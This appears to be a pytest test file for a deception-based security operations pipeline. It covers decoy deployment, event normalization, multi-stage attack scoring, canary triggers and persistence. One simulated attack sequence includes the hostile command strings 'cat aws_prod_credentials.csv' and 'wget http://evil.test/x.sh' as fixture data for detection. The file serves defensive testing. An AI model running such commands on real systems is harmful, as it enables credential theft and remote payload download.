import os
import json
import pytest
from datetime import datetime, timezone, timedelta

from modules.deception_engine import deploy_decoys, process_deception_event
from modules.behavioral_engine import build_event_sequence, analyze_behavior
from modules.pipeline import run_soc_pipeline
from storage.event_store import EventStore


@pytest.fixture
def temp_store(tmp_path):
    db_file = tmp_path / "test_soc.db"
    return EventStore(str(db_file))


@pytest.fixture
def policy_cfg():
    with open("config/policy.json", "r") as f:
        return json.load(f)


def test_1_decoy_deployment_health():
    with open("config/decoys.json", "r") as f:
        cfg = json.load(f)
    res = deploy_decoys(cfg)
    assert res["status"] == "ready"
    assert len(res["decoys"]) == 4


def test_2_single_interaction_normalization():
    raw = {
        "source_ip": "198.51.100.10",
        "protocol": "ssh",
        "event_type": "SSH_LOGIN",
        "username": "root",
        "asset_id": "decoy-ssh-01"
    }
    res = process_deception_event(raw)
    assert res["status"] == "complete"
    assert res["event"]["event_type"] == "DECOY_LOGIN"
    assert res["event"]["severity"] == "HIGH"
    assert res["initial_risk_score"] >= 25


@pytest.mark.asyncio
async def test_3_multi_event_attack_simulation(temp_store, policy_cfg):
    attacker = "198.51.100.55"
    other_ip = "198.51.100.99"
    base = datetime.now(timezone.utc)

    # Unrelated source noise
    await run_soc_pipeline(
        {"timestamp": base.isoformat(), "source_ip": other_ip, "protocol": "HTTP", "event_type": "PORT_PROBE", "asset_id": "decoy-http-admin-01"},
        temp_store,
        policy_cfg
    )

    # 5 chronological events from target attacker
    steps = [
        ("PORT_PROBE", "HTTP", "decoy-http-admin-01", None),
        ("INVALID_CREDENTIAL_USE", "SSH", "decoy-ssh-01", None),
        ("DECOY_LOGIN", "SSH", "decoy-ssh-01", None),
        ("CANARY_TRIGGER", "FILE_SYSTEM", "decoy-canary-creds-01", "cat aws_prod_credentials.csv"),
        ("DECOY_COMMAND", "SSH", "decoy-ssh-01", "wget http://evil.test/x.sh")
    ]
    final_res = None
    for idx, (etype, proto, asset, cmd) in enumerate(steps):
        final_res = await run_soc_pipeline(
            {
                "timestamp": (base + timedelta(seconds=idx * 4)).isoformat(),
                "source_ip": attacker,
                "protocol": proto,
                "event_type": etype,
                "asset_id": asset,
                "command": cmd
            },
            temp_store,
            policy_cfg
        )

    assert final_res["behavioral_detection"]["event_count"] == 5
    assert final_res["behavior"] == "MULTI_STAGE_ACTIVITY"
    assert final_res["behavioral_score"] >= 80
    assert final_res["ai_decision"]["priority"] == "CRITICAL"
    # Policy guard should hold isolation pending human approval
    assert final_res["policy_validation"]["approved_action"] == "PENDING_ANALYST_APPROVAL"


@pytest.mark.asyncio
async def test_4_canary_trigger_high_signal(temp_store, policy_cfg):
    res = await run_soc_pipeline(
        {
            "source_ip": "203.0.113.42",
            "protocol": "FILE_SYSTEM",
            "event_type": "CANARY_TRIGGER",
            "asset_id": "decoy-canary-db-01"
        },
        temp_store,
        policy_cfg
    )
    assert res["deception"]["initial_risk_score"] >= 65
    assert res["ai_decision"]["priority"] in {"HIGH", "CRITICAL"}


@pytest.mark.asyncio
async def test_5_malformed_input_graceful_degradation(temp_store, policy_cfg):
    # Broken payload without source_ip or event_type must not crash pipeline
    res = await run_soc_pipeline({"broken_field": 123}, temp_store, policy_cfg)
    assert res["deception"]["status"] == "error"
    assert "behavioral_detection" in res


@pytest.mark.asyncio
async def test_6_high_volume_burst(temp_store, policy_cfg):
    base = datetime.now(timezone.utc)
    for i in range(40):
        res = await run_soc_pipeline(
            {
                "timestamp": (base + timedelta(milliseconds=i * 100)).isoformat(),
                "source_ip": "198.51.100.200",
                "protocol": "HTTP",
                "event_type": "DECOY_HTTP_ACCESS",
                "asset_id": "decoy-http-admin-01"
            },
            temp_store,
            policy_cfg
        )
    assert res["behavioral_detection"]["event_count"] == 40


def test_7_recovery_persistence(tmp_path):
    db_path = str(tmp_path / "persist.db")
    store1 = EventStore(db_path)
    evt_res = process_deception_event({
        "source_ip": "192.0.2.88",
        "protocol": "SSH",
        "event_type": "DECOY_LOGIN",
        "asset_id": "decoy-ssh-01"
    })
    store1.store_event(evt_res)

    # Simulate component restart with a fresh EventStore instance on same DB
    store2 = EventStore(db_path)
    loaded = store2.load_related_events("192.0.2.88")
    assert len(loaded) == 1
    assert loaded[0]["source_ip"] == "192.0.2.88"
